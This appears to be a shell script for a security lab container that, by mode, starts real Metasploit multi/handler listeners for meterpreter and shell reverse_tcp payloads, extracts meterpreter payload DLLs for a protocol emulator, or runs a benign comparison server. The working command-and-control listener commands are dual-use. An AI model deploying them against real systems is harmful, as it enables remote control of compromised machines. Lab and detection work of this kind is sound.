#!/bin/sh
# Attacker side (the lab's "victim" service) for mission 288.meterpreter_session.
#   attack       real msfconsole multi/handler jobs: windows/meterpreter/reverse_tcp on 443,
#                windows/x64/meterpreter/reverse_tcp on 4444, python/meterpreter/reverse_tcp on 8001
#   attack-msf4  msf4_emu.py: Metasploit 4.15 (mid-2017) wire format, with the metsrv/stdapi DLLs and
#                meterpreter.py decrypted from this image's metasploit-payloads gem
#   attack-shell real msfconsole multi/handler for windows/shell_reverse_tcp on 4445
#   benign       benign_server.py: a length-prefixed file echo service on 4444, HTTP on 8080, telnet banner on 23
cd /usr/src/metasploit-framework || exit 1
# msfconsole leaves when its stdin ends: it reads from a pipe that never ends (tail -f /dev/null)
ready_when_listening() {   # $@ = ports; touch /tmp/ready once every port listens
  while :; do
    ok=1; for p in "$@"; do netstat -ltn | grep -q ":$p " || ok=0; done
    [ $ok = 1 ] && { touch /tmp/ready; return; }; sleep 1
  done
}
case "$MODE" in
  attack)
    ready_when_listening 443 4444 8001 &
    tail -f /dev/null | exec ./msfconsole -q -n -x "use exploit/multi/handler; set ExitOnSession false; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST 0.0.0.0; set LPORT 443; run -j; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LPORT 4444; run -j; set PAYLOAD python/meterpreter/reverse_tcp; set LPORT 8001; run -j" ;;
  attack-shell)
    ready_when_listening 4445 &
    tail -f /dev/null | exec ./msfconsole -q -n -x "use exploit/multi/handler; set ExitOnSession false; set PAYLOAD windows/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT 4445; run -j" ;;
  attack-msf4)
    mkdir -p /tmp/p
    bundle exec ruby -e 'require "metasploit-payloads"; %w[metsrv.x86.dll ext_server_stdapi.x86.dll meterpreter.py].each { |f| File.binwrite("/tmp/p/#{f}", MetasploitPayloads.read("meterpreter", f)) }' || exit 1
    ready_when_listening 443 8001 &
    exec python3 /lab/msf4_emu.py /tmp/p ;;
  benign)
    ready_when_listening 4444 8080 23 &
    exec python3 /lab/benign_server.py ;;
  *) echo "Error: unknown mode $MODE" >&2; exit 2 ;;
esac
